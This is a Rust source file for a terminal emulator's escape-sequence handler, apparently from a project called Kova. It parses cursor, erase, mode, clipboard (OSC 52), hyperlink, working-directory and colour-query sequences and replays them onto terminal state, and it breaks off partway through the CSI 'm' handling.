use parking_lot::RwLock;
use std::os::fd::OwnedFd;
use std::sync::Arc;
use vte::{Params, Perform};

use super::program_status::{self, ProgramStatus};
use super::{CursorShape, TerminalState};

/// The Kitty keyboard protocol flags this terminal implements: bit 1,
/// disambiguate escape codes. Bits 2 (report event types) and 4 (report
/// alternate keys) are not implemented, so they are never advertised back to a
/// program — the flags a program pushes are echoed minus those bits.
pub const KITTY_IMPLEMENTED_FLAGS: u8 = 1;

/// Walk up from `path` to find `.git` and extract the branch name.
/// Supports both regular repos (`.git/HEAD`) and worktrees (`.git` file pointing to gitdir).
/// Returns `None` if not in a git repo.
pub fn resolve_git_branch(path: &str) -> Option<String> {
    let mut dir = std::path::PathBuf::from(path);
    loop {
        let git_path = dir.join(".git");
        if let Some(head_content) = read_git_head(&git_path) {
            return parse_head(&head_content);
        }
        if !dir.pop() {
            return None;
        }
    }
}

/// Read the HEAD content from a `.git` path (directory or worktree file).
fn read_git_head(git_path: &std::path::Path) -> Option<String> {
    if git_path.is_dir() {
        std::fs::read_to_string(git_path.join("HEAD")).ok()
    } else if git_path.is_file() {
        // Worktree: `.git` is a file containing "gitdir: <path>"
        let content = std::fs::read_to_string(git_path).ok()?;
        let gitdir = content.trim().strip_prefix("gitdir: ")?;
        std::fs::read_to_string(std::path::Path::new(gitdir).join("HEAD")).ok()
    } else {
        None
    }
}

/// Parse HEAD content into a branch name or short hash.
fn parse_head(content: &str) -> Option<String> {
    let content = content.trim();
    if let Some(ref_path) = content.strip_prefix("ref: refs/heads/") {
        Some(ref_path.to_string())
    } else {
        // Detached HEAD — show short hash
        Some(content.chars().take(7).collect())
    }
}

/// Buffered terminal operation. Accumulated during VTE parsing (no lock held),
/// then replayed in a single write lock acquisition.
enum TermOp {
    /// Text to display (grapheme clusters from print buffer)
    Print(String),
    // Control characters
    Backspace,
    Tab,
    Newline,
    CarriageReturn,
    Bell,
    // Cursor movement
    CursorUp(u16),
    CursorDown(u16),
    CursorForward(u16),
    CursorBackward(u16),
    SetCursorPos(u16, u16),
    /// Cursor Horizontal Absolute — needs cursor_y at replay time
    SetCursorCol(u16),
    /// Vertical Position Absolute — needs cursor_x at replay time
    SetCursorRow(u16),
    /// Cursor Next Line: down N + CR
    CursorNextLine(u16),
    /// Cursor Previous Line: up N + CR
    CursorPrevLine(u16),
    SaveCursor,
    RestoreCursor,
    // Erasing
    EraseInDisplay(u16),
    EraseInLine(u16),
    EraseChars(u16),
    // Lines
    InsertLines(u16),
    DeleteLines(u16),
    DeleteChars(u16),
    InsertChars(u16),
    // Scroll
    ScrollUp(u16),
    ScrollDown(u16),
    /// top, bottom (None = use term.rows as default)
    SetScrollRegion(u16, Option<u16>),
    // Modes
    /// DEC private mode: (mode_number, on/off)
    SetDecMode(u16, bool),
    /// SM/RM non-private mode: (mode_number, on/off)
    SetMode(u16, bool),
    // SGR
    SetSgr(Vec<u16>),
    // Cursor shape (DECSCUSR param)
    SetCursorShape(u16),
    /// REP — repeat last printed char
    RepeatLastChar(u16),
    // Screen
    ReverseIndex,
    FullReset,
    // Metadata
    SetTitle(String),
    SetOsc1Title(String),
    /// path, pre-resolved git_branch
    SetCwd(String, Option<String>),
    SetLastCommand(String),
    /// OSC 133;C — command started
    CommandStarted,
    /// OSC 133;D — command completed
    SetCommandCompleted,
    // Kitty keyboard protocol
    KittyKeyboardPush(u8),
    KittyKeyboardPop(u16),
    /// OSC 8 hyperlink — None clears, Some(url) sets
    SetHyperlink(Option<String>),
    // Responses — read state during replay, write to PTY after lock release
    CursorPositionReport,
    DeviceAttributes,
    /// CSI > c — Secondary Device Attributes
    SecondaryDeviceAttributes,
    /// CSI > q — XTVERSION (terminal name and version)
    XtVersion,
    /// Charset designation: (is_g1, is_dec_graphics)
    SetCharset(bool, bool),
    /// HTS — set tab stop at cursor
    SetTabStop,
    /// TBC — clear tab stop(s)
    ClearTabStops(u16),
    /// CBT — cursor backward n tab stops
    BackTab(u16),
    /// SO/SI: shift to G1 (true) or G0 (false)
    ShiftCharset(bool),
    ReportPrivateMode(u16),
    KittyKeyboardQuery,
    /// OSC 7501 — a program reports what it is doing. `None` clears the record.
    SetProgramStatus(Option<ProgramStatus>),
    /// OSC 7501 ; ? — feature detection: the terminal answers `QUERY_REPLY`.
    ProgramStatusQuery,
    /// OSC 10/11/4;N;? — a program asks which colour the terminal draws with.
    /// Answered in `apply_ops`, where the defaults and the palette live.
    ReportColor(ColorQuery),
}

/// Which colour an OSC 4/10/11 query asks about.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ColorQuery {
    /// OSC 10 — the default foreground.
    Foreground,
    /// OSC 11 — the default background.
    Background,
    /// OSC 4;N — an entry of the 256-colour palette.
    Palette(u8),
}

pub struct VteHandler {
    terminal: Arc<RwLock<TerminalState>>,
    pty_writer: Arc<OwnedFd>,
    /// Buffer for consecutive print() calls. Flushed as a Print op
    /// before any non-print event.
    print_buf: String,
    /// Buffered operations — accumulated during parsing, replayed in apply_ops().
    ops: Vec<TermOp>,
    /// A trailing incomplete grapheme was held back at the last chunk end.
    /// Bounds the holdback to one chunk: if the stream goes quiet, the next
    /// flush shows the fragment instead of withholding it forever.
    held_tail: bool,
}

impl VteHandler {
    pub fn new(terminal: Arc<RwLock<TerminalState>>, pty_writer: Arc<OwnedFd>) -> Self {
        VteHandler {
            terminal,
            pty_writer,
            print_buf: String::new(),
            ops: Vec::with_capacity(256),
            held_tail: false,
        }
    }

    /// Flush the print buffer into a Print op.
    fn flush_print_buf(&mut self) {
        self.held_tail = false;
        if !self.print_buf.is_empty() {
            let buf = std::mem::take(&mut self.print_buf);
            self.ops.push(TermOp::Print(buf));
        }
    }

    /// Flush at PTY chunk end, holding back a trailing grapheme that the next
    /// chunk may still extend (ends with ZWJ, or an unpaired regional
    /// indicator). Flushing such a fragment would render it as a separate
    /// cluster with a different width than the completed grapheme, desyncing
    /// the row layout from the application's model.
    fn flush_print_buf_chunk_end(&mut self) {
        if self.print_buf.is_empty() {
            return;
        }
        let hold = Self::incomplete_tail_len(&self.print_buf);
        if hold == 0 || self.held_tail {
            // Complete tail, or already held once: flush everything. One
            // chunk of grace is enough — withholding longer would hide the
            // app's final output when the stream simply stops.
            self.flush_print_buf();
        } else if hold < self.print_buf.len() {
            let tail = self.print_buf.split_off(self.print_buf.len() - hold);
            self.flush_print_buf();
            self.print_buf = tail;
            self.held_tail = true;
        } else {
            // Entire buffer is one incomplete grapheme — keep it all
            self.held_tail = true;
        }
    }

    /// Byte length of a trailing fragment that may be completed by upcoming
    /// output: a grapheme ending in ZWJ, or the unpaired half of a flag.
    fn incomplete_tail_len(buf: &str) -> usize {
        use unicode_segmentation::UnicodeSegmentation;
        if buf.ends_with('\u{200D}') {
            // ZWJ joins with whatever comes next — hold the whole last grapheme
            return match buf.grapheme_indices(true).last() {
                Some((idx, _)) => buf.len() - idx,
                None => buf.len(),
            };
        }
        // Trailing run of regional indicators: odd count = half a flag pair
        let mut count = 0usize;
        for ch in buf.chars().rev() {
            if ('\u{1F1E6}'..='\u{1F1FF}').contains(&ch) {
                count += 1;
            } else {
                break;
            }
        }
        if count % 2 == 1 {
            4 // a regional indicator is always 4 bytes in UTF-8
        } else {
            0
        }
    }

    fn write_to_pty(&self, data: &[u8]) {
        let _ = rustix::io::write(&*self.pty_writer, data);
    }

    /// Take the write lock once, replay all buffered ops, release the lock,
    /// then write any PTY responses.
    pub fn apply_ops(&mut self) {
        self.flush_print_buf_chunk_end();
        if self.ops.is_empty() {
            return;
        }

        // Collect PTY responses to write after releasing the lock
        let mut pty_responses: Vec<Vec<u8>> = Vec::new();

        {
            let mut term = self.terminal.write();
            let now_secs = std::time::SystemTime::now()
                .duration_since(std::time::SystemTime::UNIX_EPOCH)
                .map(|d| d.as_secs())
                .unwrap_or(0);
            term.last_activity_secs.store(now_secs, std::sync::atomic::Ordering::Relaxed);
            // Any op may rewrite cells or shift lines: let index-keyed caches
            // (the Ctrl+F filter matches) know they must recompute.
            term.bump_content_generation();
            term.begin_batch();
            for op in self.ops.drain(..) {
                match op {
                    TermOp::Print(buf) => {
                        use unicode_segmentation::UnicodeSegmentation;
                        // Printable ASCII is one grapheme per character (the
                        // only multi-char ASCII cluster, CR LF, never reaches a
                        // print run): no segmentation, no second counting pass.
                        let char_count = if buf.is_ascii() {
                            for b in buf.bytes() {
                                term.put_char(b as char);
                            }
                            buf.len() as u64
                        } else {
                            for cluster in buf.graphemes(true) {
                                term.put_cluster(cluster);
                            }
                            buf.chars().count() as u64
                        };
                        term.printable_chars.fetch_add(char_count, std::sync::atomic::Ordering::Relaxed);
                        super::pty::GLOBAL_PRINTABLE_CHARS.fetch_add(char_count, std::sync::atomic::Ordering::Relaxed);
                    }
                    TermOp::Backspace => term.backspace(),
                    TermOp::Tab => term.tab(),
                    TermOp::Newline => term.newline(),
                    TermOp::CarriageReturn => term.carriage_return(),
                    TermOp::Bell => term.ring_bell(),
                    TermOp::CursorUp(n) => term.cursor_up(n),
                    TermOp::CursorDown(n) => term.cursor_down(n),
                    TermOp::CursorForward(n) => term.cursor_forward(n),
                    TermOp::CursorBackward(n) => term.cursor_backward(n),
                    TermOp::SetCursorPos(row, col) => term.set_cursor_pos(row, col),
                    TermOp::SetCursorCol(col) => term.set_cursor_col(col),
                    TermOp::SetCursorRow(row) => {
                        let col = term.cursor_x;
                        term.set_cursor_pos(row, col);
                    }
                    TermOp::CursorNextLine(n) => {
                        term.cursor_down(n);
                        term.carriage_return();
                    }
                    TermOp::CursorPrevLine(n) => {
                        term.cursor_up(n);
                        term.carriage_return();
                    }
                    TermOp::SaveCursor => term.save_cursor(),
                    TermOp::RestoreCursor => term.restore_cursor(),
                    TermOp::EraseInDisplay(mode) => term.erase_in_display(mode),
                    TermOp::EraseInLine(mode) => term.erase_in_line(mode),
                    TermOp::EraseChars(n) => term.erase_chars(n),
                    TermOp::InsertLines(n) => term.insert_lines(n),
                    TermOp::DeleteLines(n) => term.delete_lines(n),
                    TermOp::DeleteChars(n) => term.delete_chars(n),
                    TermOp::InsertChars(n) => term.insert_chars(n),
                    TermOp::ScrollUp(n) => term.scroll_up_region(n),
                    TermOp::ScrollDown(n) => term.scroll_down_region(n),
                    TermOp::SetScrollRegion(top, bottom) => {
                        let bottom = bottom.unwrap_or(term.rows.saturating_sub(1));
                        term.set_scroll_region(top, bottom);
                    }
                    TermOp::SetDecMode(mode, on) => {
                        match mode {
                            1 => term.cursor_keys_application = on,
                            6 => term.set_origin_mode(on),
                            7 => term.set_auto_wrap(on),
                            12 => {} // Cursor blink — ignored
                            25 => {
                                term.cursor_visible = on;
                                term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                            }
                            // Mouse tracking modes
                            1000 | 1002 | 1003 => {
                                if on {
                                    term.mouse_mode = mode;
                                } else if term.mouse_mode == mode {
                                    term.mouse_mode = 0;
                                }
                            }
                            // SGR extended mouse format
                            1006 => term.sgr_mouse = on,
                            1049 => {
                                if on { term.enter_alt_screen(); } else { term.leave_alt_screen(); }
                            }
                            // Legacy alt-screen variants (47/1047: switch
                            // without cursor save; 1048: cursor save only)
                            47 | 1047 => {
                                if on { term.enter_alt_screen(); } else { term.leave_alt_screen(); }
                            }
                            1048 => {
                                if on { term.save_cursor(); } else { term.restore_cursor(); }
                            }
                            1004 => term.focus_reporting = on,
                            2004 => term.bracketed_paste = on,
                            2026 => {
                                if on {
                                    // Don't reset the timer on nested/repeated ?2026h
                                    // within an active window — otherwise the fallback
                                    // timeout never fires and the pane stays stale for
                                    // the whole burst. But if the previous window
                                    // already EXPIRED (a ?2026l was lost), this h is a
                                    // new burst: re-arm, or sync stays dead forever.
                                    term.sync.begin();
                                } else {
                                    term.sync.end();
                                    term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                                }
                            }
                            _ => log::debug!("unhandled DEC mode: {}", mode),
                        }
                    }
                    TermOp::SetMode(mode, on) => {
                        match mode {
                            4 => term.insert_mode = on,
                            _ => log::debug!("unhandled SM/RM mode: {}", mode),
                        }
                    }
                    TermOp::SetSgr(params) => term.set_sgr(&params),
                    TermOp::SetCursorShape(ps) => {
                        term.cursor_shape = match ps {
                            0 | 1 | 2 => CursorShape::Block,
                            3 | 4 => CursorShape::Underline,
                            5 | 6 => CursorShape::Bar,
                            _ => CursorShape::Block,
                        };
                        term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    TermOp::RepeatLastChar(n) => term.repeat_last_char(n),
                    TermOp::ReverseIndex => term.reverse_index(),
                    TermOp::FullReset => {
                        let cols = term.cols;
                        let rows = term.rows;
                        let scrollback_limit = term.scrollback_limit;
                        let fg = term.default_fg;
                        let bg = term.default_bg;
                        let last_activity = term.last_activity_secs.clone();
                        *term = TerminalState::new(cols, rows, scrollback_limit, fg, bg);
                        term.last_activity_secs = last_activity;
                    }
                    TermOp::SetTitle(title) => {
                        term.title = Some(title);
                        term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    TermOp::SetOsc1Title(title) => {
                        term.osc1_title = Some(title);
                        term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    TermOp::SetCwd(path, git_branch) => {
                        term.cwd = Some(path);
                        term.git_branch = git_branch;
                        term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    TermOp::SetLastCommand(cmd) => {
                        // Outside the shell's own report window this is a program
                        // writing to its own tty, not the shell naming what it is
                        // about to run — see `last_command_slot_open`.
                        if term.last_command_slot_open {
                            term.last_command_slot_open = false;
                            term.last_command = Some(cmd);
                        } else {
                            log::debug!(
                                "Ignoring OSC 7777 outside a command start (terminal {})",
                                term.terminal_id
                            );
                        }
                    }
                    TermOp::SetHyperlink(url) => {
                        term.set_hyperlink(url);
                    }
                    TermOp::CommandStarted => {
                        log::debug!("OSC 133;C command started (terminal {})", term.terminal_id);
                        term.osc133_primed = true;
                        // The shell names the command it just started in the very
                        // next OSC 7777; nothing else gets to fill that slot.
                        term.last_command_slot_open = true;
                        term.command_completed.store(false, std::sync::atomic::Ordering::Relaxed);
                        term.command_running.store(true, std::sync::atomic::Ordering::Relaxed);
                        // Never touches `program_status`: 133;C/D do not prove the
                        // program left. omp prints them itself on every repaint of
                        // its prompt, mid-run. `Surface::check_running` retracts
                        // the record once the foreground is the shell again.
                    }
                    TermOp::SetCommandCompleted => {
                        log::debug!("OSC 133;D command completed (terminal {})", term.terminal_id);
                        // The first D with no prior C is the shell's startup
                        // precmd — swallow it (no command actually completed).
                        // Later D-without-C (a program printing 133;D itself)
                        // must still fire: the startup D already primed us.
                        if term.osc133_primed {
                            term.mark_command_completed();
                        } else {
                            term.osc133_primed = true;
                            term.command_running.store(false, std::sync::atomic::Ordering::Relaxed);
                        }
                    }
                    TermOp::KittyKeyboardPush(flags) => {
                        term.kitty_keyboard_flags.push(flags);
                    }
                    TermOp::KittyKeyboardPop(n) => {
                        for _ in 0..n {
                            term.kitty_keyboard_flags.pop();
                        }
                    }
                    // --- Responses: read current state, buffer PTY write ---
                    TermOp::CursorPositionReport => {
                        let row = term.cursor_y + 1;
                        let col = term.cursor_x + 1;
                        pty_responses.push(format!("\x1b[{};{}R", row, col).into_bytes());
                    }
                    TermOp::DeviceAttributes => {
                        pty_responses.push(b"\x1b[?62;22c".to_vec());
                    }
                    TermOp::SecondaryDeviceAttributes => {
                        // VT220-class, "firmware version" 100, no options
                        pty_responses.push(b"\x1b[>1;100;0c".to_vec());
                    }
                    TermOp::ReportColor(query) => {
                        let (code, [r, g, b]) = match query {
                            ColorQuery::Foreground => ("10".to_string(), term.default_fg),
                            ColorQuery::Background => ("11".to_string(), term.default_bg),
                            ColorQuery::Palette(index) => {
                                (format!("4;{}", index), AnsiColor::from_256(index))
                            }
                        };
                        // xterm's reply shape, and the one TUIs parse: four hex
                        // digits per channel, `rgb:rrrr/gggg/bbbb`, ST-terminated.
                        pty_responses.push(
                            format!(
                                "\x1b]{};rgb:{r:02x}{r:02x}/{g:02x}{g:02x}/{b:02x}{b:02x}\x1b\\",
                                code
                            )
                            .into_bytes(),
                        );
                    }
                    TermOp::SetCharset(g1, dec) => term.set_charset(g1, dec),
                    TermOp::SetTabStop => term.set_tab_stop(),
                    TermOp::ClearTabStops(mode) => term.clear_tab_stops(mode),
                    TermOp::BackTab(n) => term.back_tab(n),
                    TermOp::ShiftCharset(g1) => term.shift_charset(g1),
                    TermOp::XtVersion => {
                        let v = env!("CARGO_PKG_VERSION");
                        pty_responses.push(format!("\x1bP>|Kova {}\x1b\\", v).into_bytes());
                    }
                    TermOp::ReportPrivateMode(mode) => {
                        let value = match mode {
                            1 => if term.cursor_keys_application { 1 } else { 2 },
                            7 => if term.auto_wrap { 1 } else { 2 },
                            25 => if term.cursor_visible { 1 } else { 2 },
                            1000 => if term.mouse_mode == 1000 { 1 } else { 2 },
                            1002 => if term.mouse_mode == 1002 { 1 } else { 2 },
                            1003 => if term.mouse_mode == 1003 { 1 } else { 2 },
                            1004 => if term.focus_reporting { 1 } else { 2 },
                            1006 => if term.sgr_mouse { 1 } else { 2 },
                            1049 => if term.in_alt_screen { 1 } else { 2 },
                            2004 => if term.bracketed_paste { 1 } else { 2 },
                            2026 => if term.sync.is_active() { 1 } else { 2 },
                            _ => 0,
                        };
                        pty_responses.push(format!("\x1b[?{};{}$y", mode, value).into_bytes());
                    }
                    TermOp::KittyKeyboardQuery => {
                        // Only the bits this terminal actually implements:
                        // bit 1, disambiguate. A program that pushed 7 (Pi
                        // does) would otherwise believe it will receive key
                        // event types and alternate keys, and neither is sent.
                        let flags = term.kitty_flags() & KITTY_IMPLEMENTED_FLAGS;
                        pty_responses.push(format!("\x1b[?{}u", flags).into_bytes());
                    }
                    TermOp::SetProgramStatus(status) => {
                        // What the program in this pane says it is doing (OSC
                        // 7501). `None` clears the record.
                        term.program_status = status;
                    }
                    TermOp::ProgramStatusQuery => {
                        pty_responses.push(program_status::QUERY_REPLY.to_vec());
                    }
                }
            }
            // The renderer redraws a pane only when it is dirty (clean panes
            // are drawn from their cached vertices), so any batch that touched
            // the terminal marks it here rather than trusting every mutator to.
            term.dirty.store(true, std::sync::atomic::Ordering::Relaxed);
            term.end_batch();
        }
        // Write lock released — now send PTY responses without holding any lock
        for response in &pty_responses {
            self.write_to_pty(response);
        }
    }
}

/// Decode standard base64 (padding optional, whitespace skipped). None on any other byte.
pub(super) fn decode_base64(input: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(input.len() * 3 / 4);
    let mut acc: u32 = 0;
    let mut bits = 0u32;
    for &c in input {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' | b'\r' | b'\n' | b' ' => continue,
            _ => return None,
        };
        acc = (acc << 6) | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// Put text on the macOS clipboard from the parser thread. `pbcopy` rather than NSPasteboard,
/// which wants the main thread; a background thread so the PTY reader never waits on it.
fn copy_to_clipboard(text: String) {
    // The parser fuzz test feeds OSC 52 on purpose; a test run must not clobber the clipboard.
    if cfg!(test) { return; }
    std::thread::spawn(move || {
        use std::io::Write;
        // pbcopy decodes stdin with the locale's encoding. Kova launched from the Dock has no
        // LANG, so without this it reads the UTF-8 bytes as Mac Roman: "é" lands as "√©".
        let child = std::process::Command::new("/usr/bin/pbcopy")
            .env("LANG", "en_US.UTF-8")
            .stdin(std::process::Stdio::piped())
            .spawn();
        match child {
            Ok(mut child) => {
                if let Some(mut stdin) = child.stdin.take() {
                    let _ = stdin.write_all(text.as_bytes());
                }
                let _ = child.wait();
            }
            Err(e) => log::warn!("OSC 52: pbcopy failed: {}", e),
        }
    });
}

impl Perform for VteHandler {
    fn print(&mut self, c: char) {
        self.print_buf.push(c);
    }

    fn execute(&mut self, byte: u8) {
        self.flush_print_buf();
        match byte {
            0x08 => self.ops.push(TermOp::Backspace),        // BS
            0x09 => self.ops.push(TermOp::Tab),              // HT
            0x0A | 0x0B | 0x0C => self.ops.push(TermOp::Newline), // LF, VT, FF
            0x0D => self.ops.push(TermOp::CarriageReturn),   // CR
            0x07 => {                                         // BEL
                log::trace!("BEL received");
                self.ops.push(TermOp::Bell);
            }
            // SO selects G1, SI selects G0 (DEC graphics for ncurses borders)
            0x0E => self.ops.push(TermOp::ShiftCharset(true)),
            0x0F => self.ops.push(TermOp::ShiftCharset(false)),
            _ => log::debug!("unhandled execute: byte=0x{:02X}", byte),
        }
    }

    fn hook(&mut self, params: &Params, intermediates: &[u8], _ignore: bool, action: char) {
        self.flush_print_buf();
        let params: Vec<u16> = params.iter().flat_map(|p| p.iter().map(|&v| v)).collect();
        log::debug!(
            "unhandled DCS hook: action={}, params={:?}, intermediates={:?}",
            action,
            params,
            intermediates
        );
    }
    fn put(&mut self, _byte: u8) { self.flush_print_buf(); }
    fn unhook(&mut self) { self.flush_print_buf(); }

    fn osc_dispatch(&mut self, params: &[&[u8]], _bell_terminated: bool) {
        self.flush_print_buf();
        // Cap OSC payloads to 4 KiB — a title or path longer than that is hostile,
        // and we'd rather drop it than allocate unbounded memory.
        const MAX_OSC_PAYLOAD: usize = 4096;
        if params.len() >= 2 {
            match params[0] {
                b"0" | b"2" => {
                    if params[1].len() > MAX_OSC_PAYLOAD { return; }
                    let title = String::from_utf8_lossy(params[1]).into_owned();
                    log::trace!("OSC title: {}", title);
                    self.ops.push(TermOp::SetTitle(title));
                }
                b"1" => {
                    if params[1].len() > MAX_OSC_PAYLOAD { return; }
                    let title = String::from_utf8_lossy(params[1]).into_owned();
                    log::trace!("OSC 1 sticky title: {}", title);
                    self.ops.push(TermOp::SetOsc1Title(title));
                }
                b"7" => {
                    // Current working directory: file://hostname/path
                    if params[1].len() > MAX_OSC_PAYLOAD { return; }
                    let uri = String::from_utf8_lossy(params[1]);
                    // The path is a URL path: a space arrives as %20 ("Application%20Support"),
                    // and kept encoded it is a directory that does not exist.
                    let path = if let Some(rest) = uri.strip_prefix("file://") {
                        rest.find('/').map(|i| percent_decode(&rest[i..]))
                    } else {
                        None
                    };
                    if let Some(path) = path {
                        // Filesystem I/O done during parsing — no lock held
                        let git_branch = resolve_git_branch(&path);
                        self.ops.push(TermOp::SetCwd(path, git_branch));
                    }
                }
                b"52" => {
                    // OSC 52 ; selection ; base64 — a program puts text on the clipboard.
                    // Claude Code copies a mouse selection this way and then says "copied";
                    // ignoring it left the old clipboard in place under that message.
                    // A "?" payload asks to *read* the clipboard: never answered.
                    const MAX_OSC52_PAYLOAD: usize = 8 * 1024 * 1024;
                    let Some(data) = params.get(2) else { return };
                    if *data == b"?" || data.len() > MAX_OSC52_PAYLOAD { return; }
                    match decode_base64(data).map(String::from_utf8) {
                        Some(Ok(text)) => copy_to_clipboard(text),
                        _ => log::debug!("OSC 52: payload is not base64 UTF-8, ignored"),
                    }
                }
                b"133" => {
                    let sub = params[1];
                    // C/D are logged with the terminal id when the op is applied.
                    match sub.first() {
                        Some(b'C') => self.ops.push(TermOp::CommandStarted),
                        Some(b'D') => self.ops.push(TermOp::SetCommandCompleted),
                        _ => {}
                    }
                }
                b"8" => {
                    // OSC 8 ; params ; URI ST — hyperlinks
                    // params[1] = key-value params (ignored), params[2..] = URI
                    // vte splits on ';', so URIs containing ';' are split across params[2..]
                    if params.len() >= 3 {
                        // Join params[2..] with ';' to reconstruct URI
                        let uri_parts: Vec<&[u8]> = params[2..].to_vec();
                        let uri = if uri_parts.len() == 1 {
                            String::from_utf8_lossy(uri_parts[0]).into_owned()
                        } else {
                            uri_parts.iter()
                                .map(|p| String::from_utf8_lossy(p))
                                .collect::<Vec<_>>()
                                .join(";")
                        };
                        if uri.is_empty() {
                            log::trace!("OSC 8 hyperlink close");
                            self.ops.push(TermOp::SetHyperlink(None));
                        } else {
                            log::trace!("OSC 8 hyperlink: {}", uri);
                            self.ops.push(TermOp::SetHyperlink(Some(uri)));
                        }
                    }
                }
                b"7501" => {
                    if params[1].len() > MAX_OSC_PAYLOAD { return; }
                    if params[1] == &b"?"[..] {
                        self.ops.push(TermOp::ProgramStatusQuery);
                        return;
                    }
                    match program_status::parse_report(params[1]) {
                        Some(program_status::ProgramReport::Clear) => {
                            self.ops.push(TermOp::SetProgramStatus(None))
                        }
                        Some(program_status::ProgramReport::Record(status)) => {
                            // Info, not debug: this is the state the pane will
                            // show, and the log is the only way to read it back
                            // without looking at the bar.
                            log::info!(
                                "OSC 7501 program status (terminal {}): state={:?} kind={:?} progress={:?} app={:?} msg={:?}",
                                self.terminal.read().terminal_id,
                                status.state,
                                status.kind,
                                status.progress,
                                status.app,
                                status.msg.as_deref().map(|m| m.chars().take(120).collect::<String>()),
                            );
                            self.ops.push(TermOp::SetProgramStatus(Some(status)))
                        }
                        // Ignored whole: no state, unknown state, a child record,
                        // undecodable text. The previous record stays.
                        None => log::debug!("OSC 7501 report ignored"),
                    }
                }
                b"7777" => {
                    if params[1].len() > MAX_OSC_PAYLOAD { return; }
                    let command = String::from_utf8_lossy(params[1]).into_owned();
                    if !command.is_empty() {
                        log::debug!("OSC 7777 last_command: {}", command);
                        self.ops.push(TermOp::SetLastCommand(command));
                    }
                }
                b"10" | b"11" => {
                    // A TUI asks what the terminal draws with before it picks a
                    // theme (pi sends OSC 11, OSC 10, then one OSC 4 per slot).
                    // Only the query form is answered: a program *setting* the
                    // default colours stays ignored, as it always was.
                    if params[1] == &b"?"[..] {
                        self.ops.push(TermOp::ReportColor(if params[0] == b"10" {
                            ColorQuery::Foreground
                        } else {
                            ColorQuery::Background
                        }));
                    }
                }
                b"4" => {
                    // OSC 4 ; index ; ? [; index ; ? ...] — pairs, so read them
                    // two at a time instead of assuming one per escape.
                    let mut i = 1;
                    while i + 1 < params.len() {
                        if params[i + 1] == &b"?"[..] {
                            match std::str::from_utf8(params[i])
                                .ok()
                                .and_then(|index| index.parse::<u8>().ok())
                            {
                                Some(index) => self
                                    .ops
                                    .push(TermOp::ReportColor(ColorQuery::Palette(index))),
                                None => log::debug!("OSC 4: unreadable palette index, ignored"),
                            }
                        }
                        i += 2;
                    }
                }
                _ => {
                    let cmd = String::from_utf8_lossy(params[0]);
                    log::debug!("unhandled OSC: cmd={}, params_count={}", cmd, params.len());
                }
            }
        }
    }

    fn csi_dispatch(&mut self, params: &Params, intermediates: &[u8], _ignore: bool, action: char) {
        self.flush_print_buf();
        // Parameter groups: colon subparameters (ITU forms) arrive as one
        // group — only the 'm' arm reads them (via raw_groups). Every other arm
        // is positional, so we keep exactly one value per group (the first).
        // Flattening the subparameters into the list instead would shift the
        // positional params — e.g. `CSI 10;5:40 H` would feed col=5, and
        // `CSI ?7:25 l` would toggle a phantom mode 25.
        let raw_groups: Vec<Vec<u16>> = params.iter().map(|p| p.to_vec()).collect();
        let params: Vec<u16> = params.iter().map(|p| p.first().copied().unwrap_or(0)).collect();

        match (action, intermediates) {
            ('A', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorUp(n));
            }
            ('B', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorDown(n));
            }
            // 'C' = CUF (cursor forward); 'a' = HPR (horizontal position
            // relative) — same net motion, both same-row, no scroll.
            ('C', []) | ('a', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorForward(n));
            }
            ('D', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorBackward(n));
            }
            ('E', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorNextLine(n));
            }
            ('F', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorPrevLine(n));
            }
            // 'G' = CHA (cursor horizontal absolute); '`' = HPA (horizontal
            // position absolute) — identical: 1-based column, same row.
            ('G', []) | ('`', []) => {
                let col = params.first().copied().unwrap_or(1).max(1) - 1;
                self.ops.push(TermOp::SetCursorCol(col));
            }
            ('H' | 'f', []) => {
                let row = params.first().copied().unwrap_or(1).max(1) - 1;
                let col = params.get(1).copied().unwrap_or(1).max(1) - 1;
                self.ops.push(TermOp::SetCursorPos(row, col));
            }
            ('J', []) => {
                let mode = params.first().copied().unwrap_or(0);
                self.ops.push(TermOp::EraseInDisplay(mode));
            }
            ('K', []) => {
                let mode = params.first().copied().unwrap_or(0);
                self.ops.push(TermOp::EraseInLine(mode));
            }
            ('L', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::InsertLines(n));
            }
            ('M', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::DeleteLines(n));
            }
            ('P', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::DeleteChars(n));
            }
            ('S', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::ScrollUp(n));
            }
            ('T', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::ScrollDown(n));
            }
            ('X', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::EraseChars(n));
            }
            ('d', []) => {
                let row = params.first().copied().unwrap_or(1).max(1) - 1;
                self.ops.push(TermOp::SetCursorRow(row));
            }
            // VPR (line position relative): move down Pn rows, same column, no
            // scroll. Dropping it piles VPR-positioned repaints onto one row and
            // leaves the rows it should have advanced past blank.
            ('e', []) => {
                let n = params.first().copied().unwrap_or(1).max(1);
                self.ops.push(TermOp::CursorDown(n));
            }
            ('m', []) => {
                // Normalize parameter groups. Colon subparameters (ITU forms
